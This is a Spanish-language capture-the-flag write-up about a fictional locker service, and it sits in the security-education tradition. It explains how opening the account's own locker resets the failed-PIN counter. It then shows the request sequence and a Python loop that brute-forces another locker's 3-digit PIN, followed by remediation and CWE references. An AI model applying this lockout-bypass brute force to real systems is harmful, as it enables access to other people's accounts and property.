# Lo que guarda el 27: Casilleros Tagua — El bloqueo por intentos se reinicia al abrir el casillero propio

## 01 Resumen

Casilleros Tagua abre los casilleros con un PIN de tres cifras y protege cada casillero con un límite de intentos por cuenta: tras **3 PIN equivocados la cuenta se bloquea 2 minutos**. Ese límite es lo único que impediría adivinar por fuerza bruta el PIN de un casillero ajeno (hay 720 PIN posibles de tres cifras distintas).

El control de bloqueo tiene un defecto: **el contador de intentos fallidos se reinicia cada vez que la cuenta abre con éxito un casillero**. Como la cuenta de Rocío conoce el PIN de su propio casillero (el 14, PIN `507`), basta con **intercalar una apertura correcta del casillero 14 entre los intentos sobre el 27** para que el contador vuelva a cero y el bloqueo no se dispare nunca. Así se recorre todo el espacio de PIN del casillero 27 en poco más de dos minutos, sin un solo bloqueo.

Con esa técnica se encontró el PIN del casillero 27 (**`856`**), se abrió y se leyó su ficha de guarda:

**Marca:** `VDP{lote8_w25_l2d30g94ufdx6f}`

## 02 Pasos para reproducir

Datos: copia `https://fed757272703.vpd.do`. Cuenta de Rocío `rocio@tagua.test` / `la-maleta-verde-va-atras` (su casillero es el 14, PIN `507`). Objetivo: casillero 27. Todo es solo consulta; el único efecto es abrir casilleros, que el propio reto contempla.

**Paso 1 — Ingresar y situarse.** `POST /ingresar` con el formulario (`_csrf`, `correo`, `clave`) deja la cookie de sesión `tagua_sesion`. El formulario del PIN está en `GET /casilleros/27` y envía a `POST /casilleros/27/abrir` con los campos `_csrf` y `pin`.

**Paso 2 — Caracterizar el PIN y el contador.**
- Un PIN con cifras repetidas se rechaza sin gastar intento: `POST /casilleros/27/abrir` con `pin=000` → `422` «El PIN son tres cifras, todas distintas. Este no cuenta como intento.» Esto reduce el espacio a los **720** PIN de tres cifras distintas (10·9·8).
- Un PIN válido pero equivocado gasta intento: `pin=012` → `403` «no es». Al tercero, la cuenta se bloquea: `pin=014` → `423` «Bloqueada», durante 2 minutos.

**Paso 3 — Observar que abrir el propio casillero reinicia el contador.** Partiendo de la cuenta sin bloqueo:
- `POST /casilleros/27/abrir` `pin=018` → `403` (1 fallo)
- `POST /casilleros/27/abrir` `pin=019` → `403` (2 fallos)
- `POST /casilleros/14/abrir` `pin=507` → `200` «Casillero 14, abierto … PIN correcto» (apertura correcta)
- `POST /casilleros/27/abrir` `pin=021` → `403` (**no se bloquea**: el contador se reinició)
- `POST /casilleros/27/abrir` `pin=023` → `403`
- `POST /casilleros/14/abrir` `pin=507` → `200`

Con el contador en 3 fijos esta secuencia nunca llega al tercer fallo consecutivo, así que la cuenta no se bloquea.

**Paso 4 — Recorrer el espacio del PIN del 27.** Se automatiza con una sola conexión, en fila, por debajo de 20 peticiones por segundo (lo que el reto permite para el formulario del PIN): por cada candidato se envía el PIN al 27 y, tras cada fallo, se abre el 14 con `507` para reiniciar el contador. El token `_csrf` de la sesión es reutilizable entre peticiones.

Esquema (resumido) del script usado:

```python
import http.client, urllib.parse as P, itertools, re
conn = http.client.HTTPSConnection("fed757272703.vpd.do")   # una sola conexión
# ... login y obtención de _csrf (t27 para el 27, t14 para el 14) ...
for pin in ("".join(x) for x in itertools.permutations("0123456789", 3)):   # 720 PIN distintos
    st, html = post("/casilleros/27/abrir", {"_csrf": t27, "pin": pin})
    if st == 200 and "Casillero 27, abierto" in html:
        break                                   # PIN correcto encontrado
    post("/casilleros/14/abrir", {"_csrf": t14, "pin": "507"})   # reinicia el contador
```

**Paso 5 — Resultado.** El recorrido no provocó ningún bloqueo (721 respuestas, 720 «no es» + 1 apertura) y terminó en **131 segundos**. El PIN del casillero 27 resultó ser **`856`**:

```
POST /casilleros/27/abrir   pin=856
200 OK
Casillero 27, abierto
  Un ajedrez tallado en tagua, sin la dama negra
  Un sobre con monedas, contadas para siete meses más
  Una nota: «Si está leyendo esto, le toca mover»
Ficha de guarda: VDP{lote8_w25_l2d30g94ufdx6f}
A nombre de «L. Q.», sin más señas. Guardado desde el 19 de mayo de 2026.
```

**Marca:** `VDP{lote8_w25_l2d30g94ufdx6f}`

## 03 Impacto

- **El antiabuso de PIN es inútil contra un titular de cuenta.** El límite de 3 intentos/2 minutos es la única barrera que protege el PIN de un casillero ajeno. Como cualquier usuario puede reiniciar ese contador abriendo un casillero que sí controla, la barrera se anula por completo: el PIN de tres cifras se adivina en un par de minutos.
- **Acceso a casilleros de otros.** Con la cuenta de Rocío se abrió el casillero 27, que no es suyo, y se leyó su contenido y su ficha de guarda. Cualquier cliente con una cuenta y un casillero propio puede abrir los de los demás.
- **Causa raíz.** El contador de intentos fallidos se reinicia ante *cualquier* apertura correcta de la cuenta, en vez de llevar la cuenta de forma independiente por casillero objetivo y sin que un acierto en otro casillero la limpie. El límite tampoco impone una desaceleración creciente ni un tope global por ventana de tiempo.
- **Agravante de diseño.** Que las cifras del PIN deban ser todas distintas reduce el espacio de 1000 a 720 y acerca aún más el ataque; y el bloqueo de 2 minutos, al ser reiniciable, no cuesta nada.

## 04 Remediación sugerida

- **No reiniciar el contador con aperturas de otros casilleros.** Llevar los intentos fallidos por (cuenta, casillero objetivo) y limpiarlos solo tras abrir **ese** casillero, no cualquiera.
- **Tope global por ventana de tiempo.** Añadir un límite de intentos por cuenta/IP por hora que no se reinicie con aciertos, y una desaceleración creciente (backoff exponencial) entre intentos.
- **PIN más fuerte.** Tres cifras (y encima distintas) es un espacio minúsculo. Usar PIN más largos, sin la restricción de «todas distintas», o claves de un solo uso para abrir casilleros ajenos.
- **Autorización por dueño.** Un casillero debería abrirse solo desde la cuenta que lo tiene alquilado; el acceso de terceros debería requerir una autorización explícita y registrada del titular, no solo conocer el PIN.
- **Alertas.** Registrar y alertar sobre rachas de PIN fallidos y sobre aperturas de casilleros que no pertenecen a la cuenta.

## 05 Referencias

- OWASP Top 10 2021 — A07:2021 Identification and Authentication Failures (controles anti fuerza bruta).
- OWASP Authentication Cheat Sheet — Account Lockout / rate limiting.
- CWE-307: Improper Restriction of Excessive Authentication Attempts.
- CWE-837: Improper Enforcement of a Single, Unique Action (reinicio indebido del contador).
- CWE-521: Weak Password Requirements (PIN de tres cifras).
